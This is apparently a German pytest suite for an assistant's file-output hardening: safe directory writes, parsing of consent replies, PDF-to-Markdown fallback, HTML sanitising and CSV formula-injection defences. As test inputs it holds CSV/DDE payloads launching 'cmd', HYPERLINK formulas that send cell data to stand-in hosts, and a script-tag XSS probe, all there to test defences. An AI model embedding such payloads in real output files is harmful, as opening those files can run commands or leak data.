"""TASK-144: Härtung der Dateiausgabe (Funde Kritiker TASK-118 F-03/F-04, TASK-127 F-06..F-08, 2. Prüfrunde).

Verzeichnis-Deskriptor, Antworterkennung („nie“, „nicht“), Protokoll mit ``format``/``bytes``, Markdown als Ersatz bei
PDF-Fehler (DEC-008), ``<`` in eingerückten Codeblöcken, Begrenzung der Hilfsprozess-Ausgabe, CSV-Formelschutz,
Backtick-Bereinigung, ``json``/``yaml``. Kein echter Ausgabeordner: alles in ``tmp_path``.
"""

from __future__ import annotations

import contextlib
import json
import os
import stat
import sys
import time
from dataclasses import replace

import pytest

from jarvis.config import lade
from jarvis.core import pdf as pdfmodul
from jarvis.core.ausgabe import Ausgabe, AusgabeFehler
from jarvis.core.pdf import PdfErzeuger, PdfFehler, bereinige_markdown
from jarvis.sec.schwaerzung import Schwaerzer
from tests.hilfen import SimulierteUhr
from tests.test_ausgabe import _antwort, _bau, _dateien, _frage
from tests.test_dialog import START

KONF = lade().ausgabe
FAKE_PDF = b"%PDF-1.4\nfake\n%%EOF\n"


def _aus(tmp_path, erzeuger=None, **ueber):
    wurzel = tmp_path / "Out"
    wurzel.mkdir(parents=True, exist_ok=True)
    konf = replace(KONF, ordner=str(wurzel), **ueber)
    return Ausgabe(konf, tmp_path / "home", SimulierteUhr(START), Schwaerzer(), pdf_erzeuger=erzeuger), wurzel


def _monat():
    return f"{SimulierteUhr(START).jetzt():%Y-%m}"


# ── Verzeichnis-Deskriptor und fsync (Kritiker TASK-118 F-03) ─────────────────


def test_wurzel_und_monat_werden_als_verzeichnis_ohne_verknuepfung_geoeffnet_und_relativ_beschrieben(
        tmp_path, monkeypatch):
    a, wurzel = _aus(tmp_path)
    aufrufe = []
    echt = os.open

    def spion(pfad, flags, mode=0o777, *, dir_fd=None):
        aufrufe.append((os.fspath(pfad), flags, dir_fd))
        return echt(pfad, flags, mode, dir_fd=dir_fd)

    monkeypatch.setattr(os, "open", spion)
    a.schreibe("Titel", "md", "# x", "modell")
    monkeypatch.undo()
    verz = os.O_DIRECTORY | os.O_NOFOLLOW
    assert any(p == str(wurzel) and f & verz == verz and d is None for p, f, d in aufrufe)
    assert any(p == _monat() and f & verz == verz and d is not None for p, f, d in aufrufe)
    anlegen = [(p, d) for p, f, d in aufrufe if f & os.O_CREAT]
    assert anlegen and all(d is not None and "/" not in p for p, d in anlegen)


def test_verzeichnis_wird_nach_dem_umbenennen_mit_fsync_gesichert(tmp_path, monkeypatch):
    a, _ = _aus(tmp_path)
    ereignisse = []
    echt_fsync, echt_rename, echt_replace = os.fsync, os.rename, os.replace

    def fsync(fd):
        ereignisse.append("fsync-verzeichnis" if stat.S_ISDIR(os.fstat(fd).st_mode) else "fsync-datei")
        return echt_fsync(fd)

    def rename(*args, **kwargs):
        ereignisse.append("umbenennen")
        return echt_rename(*args, **kwargs)

    def replace(*args, **kwargs):
        ereignisse.append("umbenennen")
        return echt_replace(*args, **kwargs)

    monkeypatch.setattr(os, "fsync", fsync)
    monkeypatch.setattr(os, "rename", rename)
    monkeypatch.setattr(os, "replace", replace)
    a.schreibe("Titel", "md", "# x", "modell")
    monkeypatch.undo()
    assert "fsync-datei" in ereignisse and "umbenennen" in ereignisse
    nach = ereignisse[ereignisse.index("umbenennen"):]
    assert "fsync-verzeichnis" in nach
    assert ereignisse.index("fsync-datei") < ereignisse.index("umbenennen")


def test_austausch_des_monatsordners_nach_der_pruefung_lenkt_nicht_um(tmp_path, monkeypatch):
    a, wurzel = _aus(tmp_path)
    fremd = tmp_path / "fremd"
    fremd.mkdir()
    echt = Ausgabe._pruefe_grenzen

    def tausche(selbst, *args, **kwargs):
        monat = wurzel / _monat()
        monat.rename(wurzel / f"{_monat()}.alt")
        os.symlink(fremd, monat)
        return echt(selbst, *args, **kwargs)

    monkeypatch.setattr(Ausgabe, "_pruefe_grenzen", tausche)
    with contextlib.suppress(AusgabeFehler):  # Ablehnen ist ebenso richtig wie Schreiben in den geprüften Ordner
        a.schreibe("Titel", "md", "# x", "modell")
    assert not list(fremd.iterdir())


# ── Antworterkennung der Rückfrage (Kritiker TASK-118 F-04, SIC-08) ───────────


def test_ja_warum_nicht_schreibt_die_datei(tmp_path):
    o, _, _, wurzel, _, a = _bau(tmp_path, _antwort(), immer=False)
    _frage(o, "Mach daraus bitte eine Datei")
    assert "Gespeichert als" in " ".join(_frage(o, "ja, warum nicht"))
    assert len(_dateien(wurzel)) == 1 and not a.erlaubt


def test_nein_bleibt_nein_auch_mit_nicht(tmp_path):
    o, _, _, wurzel, _, _ = _bau(tmp_path, _antwort(), immer=False)
    _frage(o, "Mach daraus bitte eine Datei")
    assert "nichts gespeichert" in " ".join(_frage(o, "nein, lieber nicht"))
    assert not _dateien(wurzel)


def test_nie_wird_gespeichert_und_danach_wird_nicht_mehr_gefragt(tmp_path):
    o, fake, _, wurzel, _, a = _bau(tmp_path, _antwort(), _antwort("Zwei"), immer=False)
    _frage(o, "Mach daraus bitte eine Datei")
    antwort = " ".join(_frage(o, "nie"))
    assert "nichts gespeichert" in antwort and not _dateien(wurzel)
    assert a.nie and not a.erlaubt
    gespeichert = json.loads((tmp_path / "home" / "ausgabe" / "erlaubnis.json").read_text(encoding="utf-8"))
    assert gespeichert.get("nie") is True and not gespeichert.get("immer")
    spaeter = " ".join(_frage(o, "Und das hier auch als Datei"))
    assert "keine Dateien" in spaeter and "Soll ich" not in spaeter and not _dateien(wurzel)


def test_nie_gilt_nach_neustart_und_immer_hebt_es_auf(tmp_path):
    a, wurzel = _aus(tmp_path)
    a.verbiete_dauerhaft()
    b = Ausgabe(replace(KONF, ordner=str(wurzel)), tmp_path / "home", SimulierteUhr(START), Schwaerzer())
    assert b.nie and not b.erlaubt
    b.erlaube_immer()
    c = Ausgabe(replace(KONF, ordner=str(wurzel)), tmp_path / "home", SimulierteUhr(START), Schwaerzer())
    assert c.erlaubt and not c.nie


def test_konfigurierte_dauererlaubnis_gilt_auch_bei_gespeichertem_nie(tmp_path):
    a, wurzel = _aus(tmp_path, immer_erlaubt=True)
    a.verbiete_dauerhaft()
    assert a.erlaubt


@pytest.mark.parametrize("satz", ["nicht immer", "bitte nicht immer", "immer nicht", "auf keinen Fall immer",
                                  "nein, nicht immer", "kein immer", "niemals immer"])
def test_verneinung_hat_vorrang_vor_immer_keine_dauererlaubnis_und_keine_datei(tmp_path, satz):
    o, _, _, wurzel, _, a = _bau(tmp_path, _antwort(), immer=False)
    _frage(o, "Mach daraus bitte eine Datei")
    antwort = " ".join(_frage(o, satz))
    assert "nichts gespeichert" in antwort and not _dateien(wurzel)
    assert not a.erlaubt and not (tmp_path / "home" / "ausgabe" / "erlaubnis.json").exists()


@pytest.mark.parametrize("satz", [
    "Immer? Nee.", "immer? nö", "nö immer", "immer, no", "keinesfalls immer", "keineswegs immer", "ohne immer",
    "höchstens einmal statt immer", "nich immer", "net immer", "not immer", "never immer", "warum immer",
    "nıcht immer", "ni\u200bcht immer", "nicht\u200b immer", "nicht\ufe0f immer", "ｎｉｃｈｔ ｉｍｍｅｒ",
    "Nicht Immer", "immer?", "immer？", "¿immer", "immer؟", "immer\u037e", "immer⁇", "immer⸮", "¬ immer", "immer ~",
    "immer 👎",
    "✗ immer", "immer ≠", "❌ immer", "immer\u0338", "immer_", "immer/nein", "immer (nicht)", "ja immer nö",
    "ja immer, aber nicht"])
def test_dauererlaubnis_nur_bei_fester_positivform_alles_andere_nie_dauerhaft(tmp_path, satz):
    o, _, _, wurzel, _, a = _bau(tmp_path, _antwort(), immer=False)
    _frage(o, "Mach daraus bitte eine Datei")
    _frage(o, satz)
    assert not a.erlaubt and not (tmp_path / "home" / "ausgabe" / "erlaubnis.json").exists()
    assert len(_dateien(wurzel)) <= 1


@pytest.mark.parametrize("satz", ["immer", "ja immer", "ja immer bitte", "ja bitte immer", "immer gerne", "Ja, immer!",
                                  "ＪＡ ＩＭＭＥＲ", "ja\u200b immer"])
def test_feste_positivformen_erteilen_die_dauererlaubnis(tmp_path, satz):
    o, _, _, wurzel, _, a = _bau(tmp_path, _antwort(), immer=False)
    _frage(o, "Mach daraus bitte eine Datei")
    assert "Gespeichert als" in " ".join(_frage(o, satz))
    assert a.erlaubt and len(_dateien(wurzel)) == 1


def test_ja_aber_nicht_immer_ist_ein_einmaliges_ja_ohne_dauererlaubnis(tmp_path):
    o, _, _, wurzel, _, a = _bau(tmp_path, _antwort(), immer=False)
    _frage(o, "Mach daraus bitte eine Datei")
    assert "Gespeichert als" in " ".join(_frage(o, "ja, aber nicht immer"))
    assert len(_dateien(wurzel)) == 1 and not a.erlaubt
    assert not (tmp_path / "home" / "ausgabe" / "erlaubnis.json").exists()


@pytest.mark.parametrize("satz", ["ja immer", "immer", "Ja, immer bitte"])
def test_immer_ohne_verneinung_erteilt_die_dauererlaubnis(tmp_path, satz):
    o, _, _, wurzel, _, a = _bau(tmp_path, _antwort(), immer=False)
    _frage(o, "Mach daraus bitte eine Datei")
    assert "Gespeichert als" in " ".join(_frage(o, satz))
    assert a.erlaubt and len(_dateien(wurzel)) == 1


def test_einfaches_ja_schreibt_einmal(tmp_path):
    o, _, _, wurzel, _, a = _bau(tmp_path, _antwort(), immer=False)
    _frage(o, "Mach daraus bitte eine Datei")
    assert "Gespeichert als" in " ".join(_frage(o, "ja"))
    assert len(_dateien(wurzel)) == 1 and not a.erlaubt


# ── Anfrageprotokoll mit format und bytes (Konzept §5.5) ──────────────────────


def test_anfrageprotokoll_fuehrt_format_und_bytes_ohne_inhalt(tmp_path):
    from jarvis.core.protokoll import Anfrageprotokoll

    p = Anfrageprotokoll(tmp_path / "home", SimulierteUhr(START), Schwaerzer())
    o, *_ = _bau(tmp_path, _antwort(anzeige="## Streng geheimer Text"), protokoll=p)
    _frage(o, "Mach daraus bitte eine Datei")
    text = "".join(f.read_text(encoding="utf-8") for f in (tmp_path / "home" / "protokoll").glob("*.jsonl"))
    eintrag = json.loads(text.splitlines()[-1])
    assert eintrag["format"] == "md" and isinstance(eintrag["bytes"], int) and eintrag["bytes"] > 0
    assert eintrag["ergebnis"] == "ok" and "geheimer" not in text


# ── PDF-Fehler: Markdown als Ersatz (DEC-008, Konzept FF-14) ──────────────────


def _kaputt(markdown):
    raise PdfFehler("Absturz")


def test_pdf_fehler_legt_markdown_als_ersatz_ab(tmp_path):
    a, wurzel = _aus(tmp_path, _kaputt)
    erg = a.schreibe("Anleitung", "pdf", "# Anleitung\nrsync -a", "modell")
    dateien = _dateien(wurzel)
    assert len(dateien) == 1 and dateien[0].suffix == ".md" and erg.pfad == dateien[0] and erg.ersatz
    assert "rsync -a" in dateien[0].read_text(encoding="utf-8")
    assert not [p for p in dateien if p.suffix == ".pdf" or p.name.startswith(".teil")]


def test_pdf_ersatz_steht_mit_format_md_und_vermerk_im_journal(tmp_path):
    a, _ = _aus(tmp_path, _kaputt)
    a.schreibe("Anleitung", "pdf", "# vertrauliche Zeile", "modell")
    zeile = (tmp_path / "home" / "ausgabe" / "journal.jsonl").read_text(encoding="utf-8")
    eintrag = json.loads(zeile.splitlines()[-1])
    assert eintrag["format"] == "md" and eintrag["ersatz_fuer"] == "pdf" and "vertraulich" not in zeile


def test_pdf_ohne_md_in_der_positivliste_gibt_keinen_ersatz(tmp_path):
    a, wurzel = _aus(tmp_path, _kaputt, formate=("pdf",))
    with pytest.raises(AusgabeFehler) as fehler:
        a.schreibe("x", "pdf", "# x", "test")
    assert "PDF" in fehler.value.meldung and "nichts gespeichert" in fehler.value.meldung
    assert not _dateien(wurzel)
    assert not (tmp_path / "home" / "ausgabe" / "journal.jsonl").exists()


def test_pdf_ersatz_beachtet_die_grenze_max_bytes(tmp_path):
    a, wurzel = _aus(tmp_path, _kaputt, max_bytes=5)
    with pytest.raises(AusgabeFehler):
        a.schreibe("x", "pdf", "# langer Text " * 20, "test")
    assert not _dateien(wurzel)


def test_aktion_pdf_fehler_sagt_es_und_speichert_markdown(tmp_path):
    o, _, _, wurzel, _, a = _bau(tmp_path, _antwort(fmt="pdf"))
    a._pdf = _kaputt
    gesprochen = " ".join(_frage(o, "Mach daraus ein PDF"))
    dateien = _dateien(wurzel)
    assert len(dateien) == 1 and dateien[0].suffix == ".md"
    assert "PDF hat nicht geklappt, ich habe Markdown abgelegt" in gesprochen
    assert dateien[0].name in gesprochen


# ── Eingerückte Codeblöcke und Backticks im PDF (Kritiker TASK-127 F-07, 2. Prüfrunde) ──


def test_kleiner_als_in_eingerueckten_codeblocks_bleibt_unveraendert():
    roh = "Text davor\n\n    if a < b: x\n    c = <d>\n\nEnde <b>fett</b>\n"
    text = bereinige_markdown(roh)
    assert "    if a < b: x\n    c = <d>\n" in text
    assert "<b>" not in text and "&lt;b>" in text


def test_tabulator_eingerueckter_code_bleibt_unveraendert():
    assert "\tx < y" in bereinige_markdown("Absatz\n\n\tx < y\n")


def test_eingerueckter_text_in_einer_liste_ist_kein_code():
    text = bereinige_markdown("- Punkt\n\n    <script>alert(1)</script>\n")
    assert "<script" not in text


def test_fortsetzung_eines_absatzes_mit_einrueckung_ist_kein_code():
    text = bereinige_markdown("Ein Absatz\n    <b>weiter</b>\n")
    assert "<b>" not in text


def test_maskierter_backtick_oeffnet_keinen_codeabschnitt():
    text = bereinige_markdown("\\`<b>fett</b>`")
    assert "<b>" not in text


def test_echter_codeabschnitt_bleibt_unveraendert():
    roh = "und `<b>` im Satz"
    assert bereinige_markdown(roh) == roh


# ── Ausgabe des Hilfsprozesses wird vor dem Lesen begrenzt (Kritiker TASK-127 F-08) ──


def _py(code: str) -> list[str]:
    return [sys.executable, "-c", code]


def test_uferlose_ausgabe_des_hilfsprozesses_wird_abgebrochen_und_der_prozess_beendet(tmp_path, monkeypatch):
    monkeypatch.setattr(pdfmodul, "PDF_MAX_BYTES", 100_000)
    marke = tmp_path / "pid"
    code = (f"import os, sys; open({str(marke)!r}, 'w').write(str(os.getpid())); sys.stdin.buffer.read(); "
            "sys.stdout.buffer.write(b'%PDF-1.4')\n"
            "while True: sys.stdout.buffer.write(b'x' * 65536); sys.stdout.buffer.flush()")
    start = time.monotonic()
    with pytest.raises(PdfFehler):
        PdfErzeuger(zeitlimit_s=30.0, befehl=_py(code))("# x")
    assert time.monotonic() - start < 15  # Grenze, nicht das Zeitlimit, hat gegriffen
    pid = int(marke.read_text())
    with pytest.raises(ProcessLookupError):
        os.kill(pid, 0)


def test_gueltiges_pdf_unter_der_grenze_wird_weiter_geliefert():
    code = "import sys; sys.stdin.buffer.read(); sys.stdout.buffer.write(b'%PDF-1.4 ok')"
    assert PdfErzeuger(befehl=_py(code))("# x") == b"%PDF-1.4 ok"


def test_grosse_eingabe_blockiert_den_hilfsprozess_nicht(tmp_path):
    code = "import sys; sys.stdout.buffer.write(b'%PDF-1.4 ' + str(len(sys.stdin.buffer.read())).encode())"
    ergebnis = PdfErzeuger(zeitlimit_s=20.0, befehl=_py(code))("a" * 2_000_000)
    assert ergebnis.startswith(b"%PDF-1.4 ")


# ── CSV-Formelschutz, json/yaml (2. Prüfrunde) ────────────────────────────────


@pytest.mark.parametrize("zelle", ["=1+1", "+SUMME(A1)", "-2+3", "@bezug", "\t=cmd"])
def test_csv_zellen_mit_formelanfang_werden_entschaerft(tmp_path, zelle):
    a, wurzel = _aus(tmp_path, formate=("md", "csv"))
    erg = a.schreibe("Liste", "csv", f"name,wert\nx,{zelle}\n", "modell")
    zeilen = erg.pfad.read_text(encoding="utf-8").splitlines()
    zelle_aus = zeilen[1].split(",", 1)[1]
    # TASK-148 (SEC-F-31): ein Tabulator ist Zellgrenze, das ``'`` steht daher hinter ihm, nie vor ihm
    vorn = zelle[: len(zelle) - len(zelle.lstrip("\t"))]
    assert zelle_aus == vorn + "'" + zelle[len(vorn):]


def test_csv_harmlose_zellen_bleiben_unveraendert(tmp_path):
    a, _ = _aus(tmp_path, formate=("md", "csv"))
    erg = a.schreibe("Liste", "csv", "name,wert\nAnna,12\nBen,-\n", "modell")
    assert erg.pfad.read_text(encoding="utf-8") == "name,wert\nAnna,12\nBen,-\n"


def test_csv_zellen_in_anfuehrungszeichen_werden_ebenfalls_geprueft(tmp_path):
    a, _ = _aus(tmp_path, formate=("md", "csv"))
    erg = a.schreibe("Liste", "csv", 'name,wert\nx,"=1+1"\n', "modell")
    assert erg.pfad.read_text(encoding="utf-8").splitlines()[1] == "x,\"'=1+1\""


@pytest.mark.parametrize("zeile", ["a\t=1+1", "a\t @x", "a|=1+1", "a| =1+1", " =1+1", "x, =cmd", "a\t\t-2+3"])
def test_csv_formel_nach_tab_pipe_oder_leerzeichen_wird_entschaerft(tmp_path, zeile):
    a, _ = _aus(tmp_path, formate=("md", "csv"))
    erg = a.schreibe("Liste", "csv", f"kopf\n{zeile}\n", "modell")
    inhalt = erg.pfad.read_text(encoding="utf-8").splitlines()[1]
    assert inhalt != zeile and "'" in inhalt


def test_csv_tab_getrennte_harmlose_zellen_bleiben_unveraendert(tmp_path):
    a, _ = _aus(tmp_path, formate=("md", "csv"))
    text = "name\twert\nAnna\t12\nBen\t-5\nCy\t-\n"
    assert a.schreibe("Liste", "csv", text, "modell").pfad.read_text(encoding="utf-8") == text


@pytest.mark.parametrize("fmt", ["json", "yaml"])
def test_json_und_yaml_sind_ueber_die_positivliste_freischaltbar(tmp_path, fmt):
    a, _ = _aus(tmp_path, formate=("md", fmt))
    erg = a.schreibe("Daten", fmt, '{"a": 1}', "modell")
    assert erg.pfad.suffix == f".{fmt}"


@pytest.mark.parametrize("fmt", ["json", "yaml"])
def test_json_und_yaml_sind_in_der_voreinstellung_nicht_erlaubt(tmp_path, fmt):
    a, wurzel = _aus(tmp_path)
    with pytest.raises(AusgabeFehler):
        a.schreibe("Daten", fmt, "x", "modell")
    assert not _dateien(wurzel)


@pytest.mark.parametrize("zeile", ['x,"\ufeff=1+1"', 'x,"  =1+1"', 'x,"\t=cmd"', "\ufeff=1+1", "x,\ufeff=1+1"])
def test_csv_bom_und_fuehrende_leerzeichen_auch_in_anfuehrungszeichen(tmp_path, zeile):
    a, _ = _aus(tmp_path, formate=("md", "csv"))
    erg = a.schreibe("Liste", "csv", f"kopf,wert\n{zeile}\n", "modell")
    assert "'" in erg.pfad.read_text(encoding="utf-8").splitlines()[1]


@pytest.mark.parametrize("zelle", ['"=""x""&HYPERLINK(""http://e"")"', '"@""SUM(A1)"""', '"-""1""+2"',
                                   '"\ufeff=""x""&A1"', '"  =""x""&A1"', '"\t+""x""&A1"', '" ""=1"""'])
def test_csv_zelle_mit_doppelten_anfuehrungszeichen_wird_vor_der_pruefung_entquotet(tmp_path, zelle):
    a, _ = _aus(tmp_path, formate=("md", "csv"))
    for text in (f"kopf,wert\nx,{zelle}\n", f"kopf,wert\n{zelle},x\n"):
        zeile = a.schreibe("Liste", "csv", text, "modell").pfad.read_text(encoding="utf-8").splitlines()[1]
        if zelle == '" ""=1"""':  # beginnt mit Leerzeichen und Anführungszeichen, kein Formelzeichen
            continue
        # TASK-148 (SEC-F-31): nach einem Tabulator steht das ``'`` hinter ihm (Tabulator = Zellgrenze)
        assert "\"'" in zeile or ",'" in zeile or zeile.startswith(("'", "\"'")) or "\t'" in zeile, zeile


def test_csv_zelle_mit_escape_ohne_formel_bleibt_unveraendert(tmp_path):
    a, _ = _aus(tmp_path, formate=("md", "csv"))
    text = 'kopf,wert\nx,"sagt ""hallo"" laut"\ny,"=-ok"\n'.replace('"=-ok"', '"5 ""=""x"')
    assert a.schreibe("Liste", "csv", text, "modell").pfad.read_text(encoding="utf-8") == text


# --- TASK-148: CSV-Formelschutz lesart-unabhängig (F-19, F-20, SEC-F-30..32) ---------------------------------------

_TRENNER = (",", ";", "\t", "|")
_LEERRAUM = (" \t\ufeff\u00a0\u200b\u200c\u200d\u2060\u3000\x0b\x0c\u00ad\u2000\u2001\u2002\u2003\u2004\u2005"
              "\u2006\u2007\u2008\u2009\u200a\u202f\u205f\u1680\u180e")


def _ungeschuetzte_zellen(text: str) -> list[str]:
    """Liest ``text`` mit jedem Trennzeichen, mit und ohne ``skipinitialspace``; liefert Zellen mit Formelanfang."""
    import csv
    import io
    import re

    zahl = re.compile(r"[-+]?\d+(?:[.,]\d+)?")
    text = text.removeprefix("\ufeff")  # Tabellenprogramme lesen ein BOM am Dateianfang als Kodierungsmarke
    treffer: list[str] = []
    for trenner in _TRENNER:
        for skip in (False, True):
            for zeile in csv.reader(io.StringIO(text, newline=""), delimiter=trenner, skipinitialspace=skip):
                for zelle in zeile:
                    roh = zelle.lstrip(_LEERRAUM)
                    if len(roh) > 1 and roh[0] in "=+-@" and not zahl.fullmatch(roh):
                        treffer.append(f"{trenner!r}/{skip}: {zelle!r}")
    return treffer


_BELEGE = [
    "a, \"\n=cmd|' /C calc'!A0\n\",b",  # F-19
    'a,\ufeff"\n=1+1\n"',
    'a,\u00a0"\n=1+1\n"',
    'a;\t"\n-1+A1\n"',
    ' "x\n@SUM(A1)\n"',
    "a\t\t=1+1",  # F-20
    "a\t \t=1+1",
    "a\t\t@SUM(A1)",
    "a\t\t-2+3",
    'a,"x;=1+1"',  # SEC-F-30
    'a,"x\n=1+1&"a"""',
    'a;"x,=1+1"',
    'a;"x\n=1+1"',
    'a|"x\n@SUM(A1)"',
    "a,\t=1+1",  # SEC-F-31
    "\t=1+1",
    "a;\t@SUM(A1)",
    " \t\ufeff\u00a0=1+1",
    '""=1+1',  # SEC-F-32
    'a,""@SUM(A1)',
    'a;""=""x""&A1',
    '"=\n1+1"',  # SEC-F-77: zitierte Zelle, Formelzeichen vor Zeilenumbruch/Tab
    '"=\r\n1+1"',
    '"@\nSUM(A1)"',
    '"-\n2+3"',
    'a,"=\tHYPERLINK(""http://x"")"',
    '"-5\n+2+3"',
    "\"+1\n+cmd|' /C calc'!A0\"",
    '"=,1"',
    '"=|cmd"',
    "\u200b=1+1",  # SEC-F-79: unsichtbare Zeichen zählen als Leerraum
    "\u3000=1+1",
    "\u2007=1+1",
    "\x0b=1+1",
    "\x0c=1+1",
    "a,\u200b=1+1",
    "\u2060@SUM(A1)",
    "a;\u200d\u200c-2+3",
]


@pytest.mark.parametrize("text", _BELEGE)
def test_csv_belege_f19_f20_sec_f30_bis_32_sind_in_jeder_lesart_geschuetzt(text):
    from jarvis.core.ausgabe import entschaerfe_csv

    assert _ungeschuetzte_zellen(text) != [], "Beleg ist keine Lücke der Ausgangslage"
    assert _ungeschuetzte_zellen(entschaerfe_csv(text)) == []


def test_csv_fuzzkorpus_ist_in_jeder_lesart_geschuetzt():
    import itertools

    from jarvis.core.ausgabe import entschaerfe_csv

    vorlaeufe = ("", " ", "\t", "\ufeff", "\u00a0", " \t\ufeff\u00a0")
    nutzlasten = ("=1+1", '=""x""&A1', "@SUM(A1)", "-2+3", "+cmd|' /C calc'!A0", '""=1', "=1\n=2")
    # SEC-F-77: zitierte Zellen mit eingebetteten Zeilenumbrüchen/Tabs; SEC-F-79: unsichtbare Zeichen
    zitiert = ('"=\n1+1"', '"=\r\n1+1"', '"-5\n+2+3"', '"=\tHYPERLINK(""x"")"', '"@\nSUM(A1)"', '"-\n2+3"',
               '"+1\n+cmd|\' /C calc\'!A0"', '"=,1"', '"=|1"', '"=\t1"')
    for pre, vor, nutz in itertools.product(("", "a,", "a;", "a\t", "a|", "a\n"), vorlaeufe, zitiert):
        for unsichtbar in ("", "\u200b", "\u3000", "\x0b", "\x0c", "\u2060\u200d"):
            text = f"{pre}{unsichtbar}{vor}{nutz}"
            assert _ungeschuetzte_zellen(entschaerfe_csv(text)) == [], repr(text)
            text = f'{pre}"{vor}{unsichtbar}{nutz[1:]}'
            assert _ungeschuetzte_zellen(entschaerfe_csv(text)) == [], repr(text)
    praefixe = ("", "a,", "a;", "a\t", "a|", "a\n", 'a,"x\n', 'a;"x', 'a|"x;', '"x"', 'a,"', 'a,""')
    anzahl = 0
    for pre, vor, quote, nutz, suffix in itertools.product(praefixe, vorlaeufe, ("", '"', '""'), nutzlasten,
                                                           ("", '"', "\n", ",b")):
        text = f"{pre}{vor}{quote}{nutz}{suffix}"
        anzahl += 1
        assert _ungeschuetzte_zellen(entschaerfe_csv(text)) == [], repr(text)
    assert anzahl > 3000


@pytest.mark.parametrize("text", [
    'x,"x ""=a"""\n', 'a,"""a"""\n', 'a,"""-a"""\n', 'a,""""""\n', "a,\"\"\n", "-5,+3,-1.5\n", 'a,"+3,5"\n',
    '"-"\n', 'a,"-"\n', '"+3,5"\n', '"Zeile\n-5"\n',
    "-,=,+,@\n", "email@x.de,a-b\n", 'a,"Zitat: ""=nicht vorn"""\n', 'k,"Zeile\nzwei"\n', "a\t-5\t-\n",
    'a, "x ""=a"""\n', "Anna,12\nBen,-\n",
])
def test_csv_normale_zellen_bleiben_byte_gleich(text):
    from jarvis.core.ausgabe import entschaerfe_csv

    assert entschaerfe_csv(text) == text


def test_csv_zitierte_zelle_zahl_trenner_formel_ist_in_jeder_lesart_geschuetzt():
    """F-01 (Kritiker): Die Zahlenausnahme gilt nur für den ganzen Zellinhalt, nicht für das Stück bis zum Trenner."""
    import itertools

    from jarvis.core.ausgabe import entschaerfe_csv

    praefixe = ("", "a,", "a,b\n", "x;", "a|")
    zahlen = ("-1", "+1", "-0,5", "+12.5")
    trenner = (",", ";", "\t", "|", "\n", "\r\n")
    nutzlasten = ("+cmd|' /C calc'!A0", '+HYPERLINK(""http://x/?""&A1)', "=1+1")
    anzahl = 0
    for pre, zahl, tr, nutz in itertools.product(praefixe, zahlen, trenner, nutzlasten):
        text = f'{pre}"{zahl}{tr}{nutz}"'
        anzahl += 1
        assert _ungeschuetzte_zellen(entschaerfe_csv(text)) == [], repr(text)
    assert anzahl == 360


@pytest.mark.parametrize("text", ['\ufeff"=1+2",x\n', '\ufeff"@SUM(1)"\n', '\ufeff=1+2,x\n', '\ufeff"-cmd|x",y\n'])
def test_csv_bom_am_dateianfang_vor_zitierter_formel(text):
    """SEC-F-84: ein BOM vor einer zitierten Formelzelle darf den Schutz nicht aushebeln."""
    from jarvis.core.ausgabe import entschaerfe_csv

    assert _ungeschuetzte_zellen(text) != [], "Beleg ist keine Lücke der Ausgangslage"
    ergebnis = entschaerfe_csv(text)
    assert ergebnis != text
    assert _ungeschuetzte_zellen(ergebnis) == []
    assert ergebnis.startswith("\ufeff")



@pytest.mark.parametrize("text", [
    'geheim;x\na;=,1&HYPERLINK("https://a.invalid/?"&A1)\n', 'geheim\tx\na\t=,1&A1\n', 'a|=,1&A1\n',
    'a;+,5*2\n', 'a;-,5&A1\n'])
def test_csv_formel_mit_dezimalkomma_geschuetzt(text):
    """SEC-F-87: ``=,1`` ist mit deutschem Gebietsschema eine Formel; der Schnitt am Komma darf sie nicht verstecken."""
    from jarvis.core.ausgabe import entschaerfe_csv

    ergebnis = entschaerfe_csv(text)
    assert ergebnis != text
    assert "'=,1" in ergebnis or "'+,5" in ergebnis or "'-,5" in ergebnis


def test_csv_tausende_bom_bricht_nicht_ab():
    """SEC-F-88: viele führende BOMs dürfen keine RecursionError auslösen."""
    from jarvis.core.ausgabe import entschaerfe_csv

    ergebnis = entschaerfe_csv("\ufeff" * 5000 + '"=1+2",x\n')
    assert ergebnis.startswith("\ufeff" * 5000 + '"\'=1+2"')


@pytest.mark.parametrize("text", ["-,5,7\n", "+,5,7\n", "@,1\n", "a;-,5\n", "-,5;1\n"])
def test_csv_vorzeichen_vor_zahl_bleibt_byte_gleich(text):
    """SEC-F-90: ``-`` oder ``+`` als eigene Zelle bleibt unverändert."""
    from jarvis.core.ausgabe import entschaerfe_csv

    assert entschaerfe_csv(text) == text
